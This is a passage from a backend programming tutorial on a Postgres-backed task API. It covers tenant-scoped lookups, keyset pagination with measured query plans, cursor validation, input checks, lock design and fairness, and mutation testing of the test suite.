src/lib/pagination.ts                      # cursors, page size, "ask for one more row"
src/lib/dates.ts                           # calendar dates ("2026-12-31")
src/lib/text.ts                            # Text: string inputs, without NUL or half characters
src/lib/ids.ts                             # Id: the uuids clients send, lower-cased
src/modules/projects/projects.access.ts    # requireProject() and lockProject()
src/modules/projects/…                     # projects: schemas, service, routes
src/modules/tasks/tasks.schemas.ts         # task bodies, and the filter and sort allow-lists
src/modules/tasks/tasks.query.ts           # small pure functions that build the list query
src/modules/tasks/…                        # tasks: service, routes
test/pagination.test.ts                    # unit tests: cursors, dates, query building (no DB)
test/projects.test.ts, test/tasks.test.ts  # endpoints, roles, IDOR, races
test/task-lists.test.ts                    # filters, sorting, and walking through every page
```

`workspaces.policy.ts` gained three actions, `workspaces.access.ts` a shared lock and
advisory locks that wait in a fair queue (Concept 11), and removing a member now unassigns
their tasks.

### Concept 1: Nested resources stay inside their tenant

A task's URL names its workspace, its project and the task itself, and every lookup uses
all of those ids:

```ts
// projects.access.ts: the project must be in THIS workspace
db.project.findUnique({ where: { id_workspaceId: { id: projectId, workspaceId } } });
```

A project id from another workspace simply isn't found (404). That's the IDOR defense from
chapter 4 (Concept 5), one level deeper. The test "never reaches another workspace's
project through your own workspace" logs in as the owner of one workspace and tries the
project and task endpoints with a project id from another one.

**Copying `workspace_id` onto tasks.** A task belongs to a project, which belongs to a
workspace, so `tasks.workspace_id` repeats what `tasks.project_id` already implies. Storing
a copy like that is called **denormalization**. It lets a query find tasks by workspace
directly: removing a member unassigns all their tasks in the workspace with one indexed
update. The usual risk of a copy is that it goes wrong. Here the database rules that out:

```sql
FOREIGN KEY (project_id, workspace_id) REFERENCES projects (id, workspace_id)
```

The foreign key covers **both** columns, so a task's pair must match a real project _in
that workspace_. For that, `projects` needs a unique index on `(id, workspace_id)`
(`@@unique([id, workspaceId])` in the Prisma schema).

### Concept 2: Why paginate, and why not with OFFSET

A project can hold 5,000 tasks. Returning them all in one response would be slow for the
server, the network and the client, so lists come one **page** at a time.

The textbook way is **offset pagination**: `?page=126` becomes `LIMIT 20 OFFSET 2500`. It
has two problems:

1. **It gets slower the further you go.** The database can't jump to row 2,500: it has to
   find the first 2,500 rows and throw them away. `EXPLAIN ANALYZE` on a project with
   5,000 tasks:

   ```
   Limit (actual rows=21)
     ->  Sort (actual rows=2521)
           ->  Bitmap Heap Scan on tasks (actual rows=5000)
   ```

   All 5,000 tasks were read and sorted, to return 21 of them.

2. **Pages shift under you.** If someone adds a task while you're reading page 1,
   everything moves down one place, and the last task of page 1 shows up again at the top
   of page 2. If someone deletes one, a task is skipped and you never see it.

**Keyset pagination** (also called **cursor pagination**) asks a different question.
Instead of "skip 2,500 rows", it asks "give me the rows _after the last one I saw_". If the
list is sorted by creation time and the last task you received was created at
`00:41:40`, the next page is the tasks created after that. An index on
`(project_id, created_at)` finds that spot directly, the way you open a dictionary at "M"
without reading A to L first. Page 1 and page 126 cost the same. And tasks added or deleted
elsewhere don't move your position, because the position is a _value_, not a count.

The price: there's no "jump to page 126", only "next page", and the API doesn't return a
total (counting reads every row, which is exactly what we wanted to avoid). For feeds,
infinite scrolling and syncing, that's the right trade, and it's how most large APIs
paginate (Stripe, Slack, and GitHub's GraphQL API, for example).

**Ask for one more row.** To know whether there's a next page, the service asks the
database for `limit + 1` rows (`take: query.limit + 1`). Then `toPage()` turns them into a
page: if the extra row came back, a next page exists, and the cursor points at the last row
actually returned. The extra row itself isn't returned.

### Concept 3: The order must be total: add the id as a tiebreaker

"The tasks created after 00:41:40" breaks as soon as two tasks share a `createdAt`.
Timestamps tie more often than you'd think: a bulk import, or two requests in the same
millisecond. If the order of tied rows isn't defined, the database may return them in any
order, so a page boundary that falls inside a tie can skip or repeat tasks.

The fix: sort by `createdAt` **and then by `id`**. No two tasks share an id, so the order is
**total**: every task has exactly one place in it. The cursor stores both values, and
"after" means:

```
createdAt > v  OR  (createdAt = v AND id > lastId)
```

The paging tests insert three tasks with the same `createdAt` on purpose, then walk the list
with page sizes 1, 2, 3, 4, 7 and 10, so that page boundaries fall inside the tie. Every
walk must return every task exactly once, in the expected order. Without the tiebreaker,
the test fails.

### Concept 4: Write the condition so the index can use it

The condition above is correct, but Postgres can't use the index well with it. Here it is
halfway through a list of 5,000 tasks:

```
Index Scan using tasks_project_id_created_at_id_idx on tasks (actual rows=21)
  Index Cond: (project_id = '…')
  Filter: ((workspace_id = '…') AND ((created_at > '…') OR ((created_at = '…') AND (id > '…'))))
  Rows Removed by Filter: 2500
```

One index scan reads one continuous stretch of the index, and an `OR` of two conditions
isn't one stretch. So Postgres read the project's tasks from the beginning and threw away
the first 2,500: as slow as `OFFSET`. Our code writes the same condition differently:

```
createdAt >= v  AND  (createdAt > v OR id > lastId)
```

It selects exactly the same rows. (Check it: a row with `createdAt > v` passes both forms;
a row with `createdAt = v` passes both only if `id > lastId`; an earlier row fails both.)
But its first half is a place Postgres can start reading from:

```
Index Scan using tasks_project_id_created_at_id_idx on tasks (actual rows=21)
  Index Cond: ((project_id = '…') AND (created_at >= '…'))
  Filter: ((workspace_id = '…') AND ((created_at > '…') OR (id > '…')))
  Rows Removed by Filter: 1
```

One row thrown away instead of 2,500: only the ties at exactly `v` are read for nothing.
`afterTimestamp()` in `tasks.query.ts` builds this condition. (The `Filter` also checks
`workspace_id`, which every query adds (Concept 1) and this index doesn't hold. All of a
project's tasks are in one workspace, so that check never throws anything away.)

For `order=desc`, every comparison flips (`<=`, `<`) and Postgres reads the same index
**backward** (`Index Scan Backward` in the plan), so one index serves both directions.
There's one index per way of sorting, `(project_id, created_at, id)`,
`(project_id, updated_at, id)` and `(project_id, due_date, id)`, and each starts with
`project_id` because a list is always inside one project.

**Read the plan, don't guess.** `EXPLAIN ANALYZE <query>` runs a query and shows how
Postgres executed it: which index, the `Index Cond` (the stretch of the index it read) and
the `Filter` (rows it read, then threw away). "Rows Removed by Filter" is the number to
watch.

### Concept 5: Missing values (NULL) need a plan

Due dates are optional. Where do tasks without one go? We decided: **always last**, in both
directions, because "no deadline" is never the most urgent.

Postgres sorts `NULL` as if it were larger than any value: last in ascending order, but
_first_ in descending order. Prisma can ask for `nulls: 'last'`, and for ascending order
that matches the index. For descending order nothing matches, and we measured what
Postgres does then: it reads all 5,000 tasks of the project and sorts them, for a page of 21.

The "after" condition has the same problem. A list that ends with the `NULL`s needs an
`OR`:

```
due_date > v  OR  (due_date = v AND id > lastId)  OR  due_date IS NULL
```

Measured: `Rows Removed by Filter: 1311`. Again, no single stretch of the index.

So `TaskService` reads a page sorted by due date from **two stretches** of the
`(project_id, due_date, id)` index, one after the other:

1. The tasks **with** a due date, after the cursor, in date order. If they fill the page,
   that's it.
2. Otherwise, the rest of the page comes from the tasks **without** a due date, ordered by
   id. In the index, the `NULL`s sit together at one end, sorted by the next column (`id`),
   so they are a stretch too.

**Ask for the order the index has.** The first version sorted that second read by `id`
alone. Every due date in it is `NULL`, so sorting by the due date first changes nothing,
or so it seems. But Postgres only treats a column as fixed when the condition is `=`, and
`due_date IS NULL` isn't one. So it didn't know that the undated tasks are already in id
order in the index, and walked the primary key instead, through the tasks of every project:

```
Index Scan using tasks_pkey on tasks (actual rows=21)
  Filter: ((due_date IS NULL) AND (project_id = '…') AND (workspace_id = '…'))
  Rows Removed by Filter: 1924
```

Sorted by `due_date, id`, the order the index is in, it reads exactly the stretch it needs
(here, after a cursor):

```
Index Scan using tasks_project_id_due_date_id_idx on tasks (actual rows=21)
  Index Cond: ((project_id = '…') AND (due_date IS NULL) AND (id > '…'))
  Filter: (workspace_id = '…')
```

Both return the same rows in the same order, so no test can tell them apart; only the plan
shows the difference. `dueDateOrder()` in `tasks.query.ts` gives both reads the index's
order, and its comment says why, so that nobody "simplifies" it back.

When a page ends among the undated tasks, the cursor's value is `null`, and the next page
only reads the second stretch. Page boundaries right at the switch from dated to undated
tasks are covered by the "walk every page" tests.

**Two reads, one snapshot.** By default, each SQL statement sees the database as it is
when that statement starts. So between our two reads, another request could set or clear
a task's due date and commit, and one page would then hold that task twice (once in each
stretch) or not at all. The review reproduced it: while due dates changed, 5 to 26 pages
out of 1,200 came back wrong. The fix runs both reads in one transaction at the
**`REPEATABLE READ`** isolation level, where every statement sees the same **snapshot**:
the database as it was at the transaction's first read. Reads never block writes in
Postgres, so this costs nothing but the `BEGIN` and `COMMIT`. The test "reads a due-date
page from one snapshot" changes four due dates while five pages are read, twenty times
over; with two separate snapshots, it fails in the first rounds.

### Concept 6: The cursor is opaque, not secret, and validated

The cursor is JSON (the list it belongs to, the sort, the order, the last task's sort value
and its id), encoded as **base64url** so it's safe to put in a URL:

```
{"scope":"tasks:7c1e4a52-…","sort":"dueDate","order":"asc","value":"2026-12-01","id":"0b9d6c43-…"}
  → eyJzY29wZSI6InRhc2tzOjdjMWU0YTUyLTNkNTUtNGYwZS04YTc3LTJiOWU2ZjFkMGMzMyIsInNvcnQiOi…
```

- **Opaque:** clients must not build or change it, only send it back. That leaves us free
  to change what's inside later.
- **Not secret:** anyone can decode base64. That's fine, because the cursor holds nothing
  the client didn't already see in the page. It isn't signed either, so an edited cursor
  that is still valid is accepted; all it can change is where the client resumes a list it
  may read anyway. (If it had to be tamper-proof, we would sign it with an HMAC, like a
  JWT.)
- **It carries values, not only an id.** "After task X" would need task X to still exist.
  With the values, a cursor keeps working even if that task was deleted in the meantime
  (tested).
- **Validated like any input.** Base64 that isn't JSON, JSON of the wrong shape, an id that
  isn't a uuid, a value that isn't a timestamp: all `400 INVALID_CURSOR`.
- **It only works for the list it came from.** The cursor records its list (the `scope`:
  `tasks:<projectId>` or `projects:<workspaceId>`) and the sort and order it was made for.
  A cursor from another project's tasks, or from a list sorted another way, is refused,
  instead of silently returning a page that makes no sense. (The first version only
  checked the sort and order; the review found that a cursor from another project, sorted
  the same way, was accepted.) Both sides of that comparison must spell the id the same
  way, which is why ids are lower-cased on the way in (Concept 12).
- **Its values are checked, too.** A tampered cursor with the date `0000-01-01` is valid
  ISO 8601, but Postgres has no year 0 and would fail the query: a `500`. So cursor
  timestamps must be from 1970 on and dates from 1900 on. The test "refuses a tampered
  cursor with year 0, with 400 and not 500" is there because of this.

Filters aren't stored in the cursor, so a client should send the same filters with every
page. (Exercise 7 asks what it would take to enforce that too.)

### Concept 7: Filtering and sorting with allow-lists

Every filter and sort is spelled out in the Zod schema: `sort` must be one of three field
names, `status` one of three values, and so on. Nothing from the query string ever becomes
a column name or SQL text. That's an **allow-list**: we list what's allowed, and anything
else is a `400`. (The opposite, a block-list, tries to list what's forbidden, and always
forgets something.)

- **Lists:** `status=TODO,IN_PROGRESS` is split on the commas and each item is checked
  against the enum. A list has at most 3 items and 100 characters.
- **Ranges:** `dueFrom` and `dueTo` both include their day, and a `dueFrom` after `dueTo`
  is a `400`: a clear error beats a mysteriously empty list.
- **Filters add up:** each one adds a condition, and a task must match all of them
  (`taskFilters()` in `tasks.query.ts`).

**Search, and a trap in LIKE.** `q=report` becomes `title ILIKE '%report%'`. In `LIKE`
patterns, `%` means "any text" and `_` means "any one character". Prisma's `contains` does
**not** escape them. We checked: a search for `100%` also found "100 apples", and `a_b`
found "axb". `escapeLike()` puts a backslash before `%`, `_` and the backslash itself, and
the tests search for exactly those titles.

A `%…%` search can't use a normal index, so it reads every task of the project (at most
`MAX_TASKS_PER_PROJECT`). Exercise 3 makes it fast with a trigram index.

### Concept 8: A due date is a day, not a moment

`createdAt` is a **moment**: `2026-11-19T16:31:05.123Z`, the same instant everywhere on
Earth. A due date is a **calendar day**: "December 31st". If we stored it as a moment,
midnight UTC on the 31st would still be the 30th in New York, and a client there would show
the wrong day.

So `due_date` is a Postgres `DATE` column (no time, no time zone), and the API sends and
receives `"2026-12-31"`. Prisma represents a `DATE` as a JavaScript `Date` at midnight UTC;
`dateFromIso()` and `isoFromDate()` in `src/lib/dates.ts` convert both ways, and no other
code needs to know.

The `IsoDay` schema checks that the day exists (`2028-02-29` is fine, `2026-02-29` and
`2026-02-30` are not) and is from 1900 on.

### Concept 9: PATCH: a missing field and `null` mean different things

`PATCH` changes only the fields you send. For a field that can be empty, JSON can say three
different things:

```
{ "title": "New title" }       dueDate is missing: keep it as it is
{ "dueDate": null }            clear it
{ "dueDate": "2026-12-31" }    set it
```

The API keeps that difference: a missing field is left alone, and `null` clears the due
date or the assignee. A `PATCH` with nothing to change (`{}`, or only unknown fields) is a
`400` instead of a silent no-op.

With `exactOptionalPropertyTypes` (chapter 3), TypeScript won't let `{ title: undefined }`
slip through to Prisma by accident: `taskChanges()` adds a field to the update only if it
was sent.

### Concept 10: Who may do what, including "it's mine"

| Action                          | Who                                                 |
| ------------------------------- | --------------------------------------------------- |
| Read projects and tasks         | Every member                                        |
| Create, rename, delete projects | ADMIN and OWNER (`projects:manage`)                 |
| Create and edit tasks           | Every member (`tasks:write`)                        |
| Delete a task                   | Its creator, or ADMIN and OWNER (`tasks:deleteAny`) |

The last row is an **ownership-based** rule: it depends on the task, not only on your role.
The role part stays in the policy table, and the service adds "or you created it":

```ts
if (task.createdById !== userId && !can(membership.role, 'tasks:deleteAny')) {
  throw Errors.forbidden('Only the creator of a task, or an admin, can delete it');
}
```

### Concept 11: Shared and exclusive locks, a fair queue, and a fixed lock order

Chapter 4's rule was "lock, then check, then write", and it applies here too. But task edits
are frequent and come from every member, and making them wait for one another would be
wasteful. So the workspace lock comes in two strengths:

| Lock                             | How many at once | Used by                                                             |
| -------------------------------- | ---------------- | ------------------------------------------------------------------- |
| `lockWorkspace()` (exclusive)    | one transaction  | membership and role changes, workspace renames, creating a project  |
| `lockWorkspaceShared()` (shared) | many             | editing and deleting projects; creating, editing and deleting tasks |

The two conflict: while any task write holds the shared lock, no membership or role can
change, and the other way round. That keeps true, until we commit, what we checked at the
start: that the caller is still a member with the right role, and that the new assignee is
still a member.

That last one is an invariant: **a task is only ever assigned to a member**. Removing a
member unassigns their tasks, in the same transaction. Without the shared lock, this could
happen:

```
assign request:  is Dana a member? yes ✓ .............................. insert task for Dana ✓
remove request:  ............. delete Dana's membership, unassign her tasks ✓
```

The remove request couldn't see the new task (it wasn't committed yet), so the task stayed
assigned to someone who's no longer a member. The test "never leaves a task assigned to
someone who is no longer a member, even under a race" removes Dana while four requests
assign her, four times over. Without the shared lock, it failed in 5 runs out of 5.

**A shared lock can starve an exclusive one.** The first version used row locks on the
workspace's row: `FOR SHARE` for task writes, `FOR UPDATE` for membership changes. The
second review found the trap in that. Postgres row locks don't wait in line: a new
`FOR SHARE` joins the transactions that already share the row at once, even while a
`FOR UPDATE` is waiting for them to finish. So the exclusive lock only gets in at an
instant when nobody holds the shared one, and with a steady stream of task edits, that
instant never comes. The review measured it: while Carol edited one task from three loops
at once, the owner couldn't remove her. The removal waited until the 10-second timeout and
failed with a `500`. Requests from an outsider could hold up a rename the same way. This is
called **starvation**: nothing is stuck for good, but one waiter never gets its turn.

The fix is an **advisory lock**: a lock on a number that we choose, managed by Postgres
like its other locks and released at `COMMIT` or `ROLLBACK`
(`pg_advisory_xact_lock_shared()` and `pg_advisory_xact_lock()`). These locks wait in a
**fair queue**: once an exclusive request is waiting, new shared requests wait behind it.
The same test now removes Carol in about 20 ms, and still in about 70 ms with 24 loops of
edits. The number comes from the workspace's id (a fixed first number that says "a
workspace", then a hash of the id). Two workspaces whose ids hash to the same number would
wait for each other now and then: slower, never wrong. The test "lets the owner remove a
member who keeps editing a task: the locks are fair" fails with the row locks, in 3 runs
out of 3.

The same trap can't catch `lockProject()` and `lockTask()`: every transaction that locks
those rows asks for the same strength, `FOR UPDATE`, and transactions waiting for the same
exclusive row lock wait in line. It takes two strengths on one row, from different
transactions, to starve one of them. (Exercise 10 looks at the one place where that still
happens.)

**Exclusive locks where a count matters.** Quotas are counted under an exclusive lock, as
in chapter 4: the workspace's before counting projects, and the project row
(`lockProject()`) before counting tasks. Two task creations in the same project wait for
each other; in different projects, they don't.

**Lock the row you're about to change.** Editing or deleting a task first locks it
(`lockTask()`, which looks it up by workspace, project and task id). That's also the
existence check, so a delete racing an edit gets a clean `404` instead of failing halfway
with a `500`. In the same way, a task created while its project is being deleted gets a
`404` or is deleted with the project (tested). With `lockProject()` reduced to a plain
lookup, that test saw `500`s in every run.

**Lock order: workspace, then project, then task.** Every transaction takes its locks in
that order, so two transactions can never each hold a lock the other is waiting for (the
deadlock from chapter 4). Postgres also takes locks you didn't ask for: inserting a task
checks its foreign keys with a light `FOR KEY SHARE` lock on the project row and on the
users it references. Those come at the end, so they keep the order.

**Every running copy of the API must take the same lock.** During a **rolling deploy**, the
old version keeps serving requests next to the new one for a while, and the old version's
row lock and the new advisory lock don't wait for each other. The third check (see "What
the review found") showed what that allows: with the old code's SQL in one transaction and
the new code in another, a task was assigned to a member who was being removed, and a
workspace was left with no owner. It can't happen here, because no release of the API ever had
the row locks: both are under `[Unreleased]` in the changelog. If one had, the switch would
take two releases, like renaming a column: first take both locks, then drop the old one.
CONTRIBUTING.md now says so.

### Concept 12: The Power of Ten rules in this chapter

**Rule 3: everything has a bound.**

| What                   | Bound                             | Where                                   |
| ---------------------- | --------------------------------- | --------------------------------------- |
| Page size              | default 20, at most 100           | `LIMITS.pageSizeDefault`, `pageSizeMax` |
| Cursor length          | 512 characters                    | `LIMITS.cursorMaxLength`                |
| Projects per workspace | 20 (at most 1,000)                | `MAX_PROJECTS_PER_WORKSPACE`            |
| Tasks per project      | 5,000                             | `MAX_TASKS_PER_PROJECT`                 |
| Tasks per workspace    | projects × tasks, at most 100,000 | `LIMITS.tasksPerWorkspaceMax`           |

The task list is paginated, so its quota may go above `LIMITS.listMax`: the page size
bounds the response, and the quota bounds storage and the cost of a search. Even the test
helper that follows `nextCursor` gives up after 100 pages, so a bug can't make it loop
forever (rule 2).

**Quotas multiply.** The first version allowed 100 projects of 5,000 tasks: 500,000 tasks
in one workspace. The review measured what that means for removing a member, which
unassigns all their tasks in one statement while the workspace is locked: 8.3 seconds for
a member assigned to 500,000 tasks, close to the 10-second statement timeout. A little more
and that member could never be removed. So `env.ts` now refuses settings where projects
per workspace times tasks per project is above 100,000, and the default is 20 projects. At
100,000 tasks, the same removal took about 1.5 seconds. A bound on each part isn't enough;
what a request has to touch is what needs the bound.

**Rule 5: assert what can't happen.** `toPage()` asserts that the query returned at most
`limit + 1` rows. More would mean the query is wrong, and quietly cutting the list would
hide that bug.

**Rules 4 and 9: small, simple functions.** The list query is built from small pure
functions in `tasks.query.ts` (filters, order, "after the cursor"), each easy to read and
to test without a database. ESLint allows at most four parameters, so the ids from the URL
travel as one object (`ProjectRef`, `TaskRef`), straight from Fastify's `request.params`.

**Rule 7: check every input.** Comma-separated lists are checked item by item, and dates for
existence and range. `test/input-bounds.test.ts` now covers the project and task schemas
too (a `date` string has a fixed length, like a `uuid`).

Every string a client sends that we store or search now also refuses the **NUL character**
(`U+0000`, `%00` in a URL). It's valid JSON and valid Unicode, but Postgres text can't hold
it, so a title or a search with one failed in the database: a `500`. The review found it in
every text field, including the workspace and user names of earlier chapters. Input schemas
now start from `Text` (`src/lib/text.ts`) instead of `z.string()`, and `input-bounds.test.ts`
sends a NUL to every free-text field of every input schema (all but one, see below) and
expects the `400`.

The second review found two more things about strings:

- **Half a character.** JavaScript strings are UTF-16, where some characters, like most
  emoji, take two code units: a **surrogate pair**. JSON can send one half on its own
  (`"\uD800"`), which is no character at all. The database driver quietly turned it into
  `�` (U+FFFD), so the API answered `201` with a different title than the one it was sent.
  `Text` now refuses it too (`isWellFormed()`), and the input test sends it to every field.
- **One exception, on purpose: the login password.** Before `Text`, sign-up took any
  string, so an account may have a password with a NUL in it. A login that refused such a
  password would lock that account out for good (there's no password reset yet), and the
  NUL was never a problem there: a password is only hashed and compared, never stored. So
  the login takes any string. The rule behind it: **checks on new data may get stricter,
  but checks against old data must accept what was once allowed.** The test keeps the
  exception in a list with its reason, so it can't spread quietly: 22 fields are checked,
  and 1 is exempt.

**One spelling per id.** Ids from clients are checked as uuids and lower-cased on the way
in (`Id` in `src/lib/ids.ts`). Postgres compares uuids by value, so an id in capitals finds
the same row. But our code also compares ids as text: "is the member being removed the
caller?", "was this cursor made for this list?". The second review found both going wrong
when a client writes uuids in capitals (some do, like Swift's `uuidString`): page 2 of a
list failed with `INVALID_CURSOR`, and a member leaving the workspace got a `403`. Turning
every input into one **canonical form** at the edge means no comparison inside has to
think about it.

A third check found one id that still got two answers. `z.uuid()` checks a uuid's version
and variant digits, and makes an exception for the max uuid (`ffffffff-…`), but only in lower
case: in capitals it was a `400`, in lower case a `404`. `Id` now checks only the shape
Postgres reads, 8-4-4-4-12 hex digits in either case (`z.guid()`), so every spelling of an
id gets the same answer.

### What the review found

Before the pull request, the code was reviewed from three angles (pagination, concurrency
and security), and every finding was reproduced before it was fixed:

| Found                                     | What could happen                                                                                       | Fix                                                                |
| ----------------------------------------- | ------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------ |
| A due-date page read with two statements  | A task whose due date changed in between was on the page twice, or missing (5 to 26 pages in 1,200)     | Both reads in one `REPEATABLE READ` transaction (Concept 5)        |
| The NUL character in a text field         | A `500` instead of a `400`, in every text field, the names of earlier chapters included                 | `Text` instead of `z.string()` for every input string (Concept 12) |
| Cursors only checked their sort and order | A cursor from another project's tasks, sorted the same way, was accepted                                | The cursor records its list (Concept 6)                            |
| 100 projects × 5,000 tasks per workspace  | Removing a member assigned to 500,000 tasks took 8.3 of the 10 seconds allowed                          | At most 100,000 tasks per workspace (Concept 12)                   |
| Tests that expected creation order        | Two rows created in the same millisecond are ordered by their random ids, so a test failed now and then | Tests set the timestamps themselves, or compare sets               |

The review also tried these, and found nothing: random and malformed input on every
endpoint (no other `500`s), many requests racing in one workspace (no deadlock, no broken
invariant), and a role change waiting behind heavy task traffic (about 40 ms). That last
one was wrong, as the second review showed: it found the traffic that does block it.

The last row is worth remembering. A test that fails "now and then" is a **flaky test**, and
it's a bug report about the test: here, it assumed that rows created one after the other
get different timestamps. They usually do, which is exactly why it took a while to show.

After those fixes, a second, shorter review went over the code again, reproducing each
finding, and checked this chapter against the code:

| Found                                     | What could happen                                                                                    | Fix                                                        |
| ----------------------------------------- | ---------------------------------------------------------------------------------------------------- | ---------------------------------------------------------- |
| Shared row locks don't wait in line       | A member editing a task from three loops kept the owner from removing them: a `500` after 10 seconds | Advisory locks, which keep a fair queue (Concept 11)       |
| Ids compared as text, as the client typed | With ids in capitals, page 2 of a list was `400 INVALID_CURSOR`, and leaving a workspace a `403`     | Ids are lower-cased on the way in (Concept 12)             |
| The undated tasks read in id order        | Postgres walked the primary key through every project's tasks: 1,924 rows read and dropped for 21    | Read them in the index's order, `due_date, id` (Concept 5) |
| Half of a surrogate pair accepted         | Stored as `�`: a `201`, and a title other than the one sent                                          | `Text` refuses it (Concept 12)                             |
| The login password refused NUL            | An account whose password had a NUL could never log in again                                         | Any string at login (Concept 12)                           |

It also corrected this chapter: the plans in Concept 4 had been simplified and are now the
measured ones, `toPage()` doesn't query the database (the service does), and SECURITY.md
said that an edited cursor gets a `400`, though one that is edited and still valid is
accepted (Concept 6). While fixing all this, we checked one more lock and found nothing: a
user's session refresh, while eight loops assigned tasks to them, waited about 20 ms
(Exercise 10).

The first row is the one to remember from this review. The first review had measured a
role change behind heavy traffic, and it was fast; the second sent a different kind of
traffic, requests that queue for one task while already holding the shared lock, so that
their shared locks always overlap. **A test that passes only shows that this one way of
trying found nothing.**

A third check, just before merging, went over those fixes and this chapter once more, and
found three smaller things:

| Found                          | What could happen                                                          | Fix                                                                    |
| ------------------------------ | -------------------------------------------------------------------------- | ---------------------------------------------------------------------- |
| The max uuid in capitals       | `FFFFFFFF-…` got a `400`, `ffffffff-…` a `404`: one id, two answers        | `Id` checks only the shape, with `z.guid()` (Concept 12)               |
| Old and new locks side by side | In a rolling deploy, the old and new versions wouldn't wait for each other | None needed: no release had the row locks (Concept 11)                 |
| Docs that said too much        | "Every string refuses NUL", "every change to a workspace takes its lock"   | Reworded: the login password and revoking an invitation are exceptions |

Revoking an invitation needs no lock: it's a single conditional update, and if it races a
role change, the result is the same as if it had come just before it.

### How we know the tests work

A test proves only what it checks. So each important test was run against the bug it's
meant to catch: we put the bug in on purpose, ran the test, and took the bug out again.

| Bug put in on purpose                                         | Caught by                                   |
| ------------------------------------------------------------- | ------------------------------------------- |
| No shared lock on the workspace                               | the assignment-vs-removal race (5 out of 5) |
| `lockProject()` reduced to a lookup without a lock            | task creation vs project deletion (`500`s)  |
| Projects counted under the shared lock, not the exclusive one | the project quota race (3 out of 3)         |
| Tasks counted without locking the project                     | the task quota race (3 out of 3)            |
| Due-date pages never reading the tasks without a due date     | the "walk every page" test                  |
| Undated tasks paged in the wrong id direction                 | the "walk every page" test                  |
| No id tiebreaker                                              | the "walk every page" test                  |
| The cursor pointing at the extra row, not the last one        | the "walk every page" test                  |
| Each due-date read with its own snapshot (`READ COMMITTED`)   | the one-snapshot race (5 out of 5)          |
| The cursor's list (`scope`) not checked                       | the tests with a cursor from another list   |
| A project name or `q` accepting the NUL character             | the NUL tests (`500` instead of `400`)      |
| No bound on projects × tasks                                  | the environment validation test             |
| Row locks (`FOR SHARE`, `FOR UPDATE`) for the workspace again | the fair-lock test (`500`, 3 out of 3)      |
| The exclusive workspace lock taken as a shared one            | the two-owners-leave race (3 out of 3)      |
| Ids not lower-cased                                           | the tests with ids in capitals              |
| `Text` accepting half of a surrogate pair                     | the input tests (`201` instead of `400`)    |
| The login password refusing the NUL character                 | the login test with an old password         |
| `Id` built on `z.uuid()` again                                | the test with the max uuid in capitals      |

This is called **mutation testing**: change the code in a small, wrong way (a "mutant")
and check that some test fails. A mutant that survives points at a missing test. The query
plans in Concepts 2, 4 and 5 were measured the same way, with `EXPLAIN ANALYZE` on 20
projects of 5,000 tasks each, instead of assumed.

One mutant survives on purpose: reading the undated tasks in id order (Concept 5) returns
the same rows in the same order, so no test can catch it. Some things only a measurement
shows. For those, the code says why it's written that way, and the measurement is written
down next to it.

### Build it yourself

1. Add `Project` and `Task` to the schema with the composite foreign key, migrate, and read
   the SQL. Try to insert a task whose `workspace_id` doesn't match its project's.
2. Write projects first (create, read, rename, delete) with their role checks, and the IDOR
   test with a project from another workspace.
3. Add tasks, still without the list. Test "assign someone who isn't a member" (400) and the
   delete rule (creator or admin).
4. Add the list with `OFFSET` first. Insert 5,000 tasks with SQL and compare
   `EXPLAIN ANALYZE` for page 1 and page 126. Then switch to keyset pagination and compare
   again.
5. Write the "walk every page" test with tied timestamps, and watch it fail without the id
   tiebreaker.
6. Add `sort=dueDate`, first as one query with `nulls: 'last'`, and read its plan in
   descending order. Then split it into the two stretches.
7. Add the filters, one test each. Search for `100%` before and after `escapeLike()`.
8. Without `lockWorkspaceShared()`, run the race test that removes a member while assigning
   them tasks, and watch the invariant break. Then add the lock.
9. Make the workspace locks row locks: `SELECT id FROM workspaces WHERE id = $1 FOR SHARE`
   in `lockWorkspaceShared()`, and `FOR UPDATE` in `lockWorkspace()`. Run "lets the owner
   remove a member who keeps editing a task", and watch the removal fail after 10 seconds.
   Then put the advisory locks back.

### Exercises

1. **Total count.** Clients want "showing 20 of 1,234". Add `?include=total`, which also
   returns how many tasks match. Why should it be optional? What does it cost with
   100,000 tasks?
2. **My tasks.** Add `GET /workspaces/:id/tasks?assigneeId=me`, across all projects. Which
   index serves it? Do you need a new one?
3. **Fast search.** Enable the `pg_trgm` extension, add a GIN trigram index on `title`, and
   compare `EXPLAIN ANALYZE` for `q=report` before and after.
4. **Move a task.** Let `PATCH { "projectId": … }` move a task to another project in the
   same workspace. Which locks, in which order? What does the composite foreign key do if
   someone tries to move it into another workspace's project?
5. **A cheaper quota.** Counting tasks reads up to `MAX_TASKS_PER_PROJECT` index entries per
   creation. Keep a `task_count` column on projects instead. What must update it, and what
   makes sure it stays right?
6. **Row comparison.** Postgres can compare rows: `(created_at, id) > ($1, $2)` reads one
   stretch of the index with no filter at all (try it with `EXPLAIN ANALYZE`). Prisma can't
   express it. Is it worth a raw SQL query? What about `order=desc`, and the due date with
   its `NULL`s?
7. **Filters in the cursor.** Today, changing the filters between pages goes unnoticed. Put
   a hash of the filters in the cursor and refuse a mismatch. Is it worth it?
8. **Previous page.** Add `prevCursor`. Hint: query in the opposite order, then reverse the
   rows.
9. **Sort by priority.** Postgres orders an enum by its declaration: `LOW < MEDIUM < HIGH`.
   What would the cursor's `value` be, and which index would you need?
10. **Two strengths on one row.** `lockUser()` takes `FOR UPDATE` on a user's row, and
    assigning a task to that user takes `FOR KEY SHARE` on the same row (the foreign key
    check). Could a stream of assignments hold up that user's token refresh, the way task
    edits held up a removal? Write the test; we measured about 20 ms. Why is it so
    different from Concept 11's case? Would `FOR NO KEY UPDATE` be enough for what
    `lockUser()` protects?

### Words to know

nested resource · denormalization · composite foreign key · pagination · offset pagination ·
keyset (cursor) pagination · tiebreaker · total order · index scan · `EXPLAIN ANALYZE` ·
index condition vs filter · backward index scan · `NULLS FIRST` / `NULLS LAST` · opaque
cursor · base64url · allow-list vs block-list · `LIKE` wildcards and escaping · calendar date
vs timestamp · `PATCH` semantics (missing vs `null`) · ownership-based permission · shared
vs exclusive lock · row lock (`FOR SHARE`, `FOR UPDATE`) · advisory lock · starvation and
fair queue · lock order · rolling deploy · isolation level (`READ COMMITTED`,
`REPEATABLE READ`) · snapshot · NUL character · UTF-16 surrogate pair · canonical form ·
mutation testing · flaky test

## Chapter 6: Consistent errors, logs you can trust, and OpenAPI docs

### What we built

The API now describes itself. Start it with `npm run dev` and open
<http://localhost:3000/docs>:

```
GET /docs        an interactive page: every route, what it accepts and answers ("Try it out" sends real requests)
GET /docs/json   the OpenAPI document itself
GET /docs/yaml   the same, in YAML
```

The same document is committed as `openapi.json`, so a change to the API shows up in code
review.

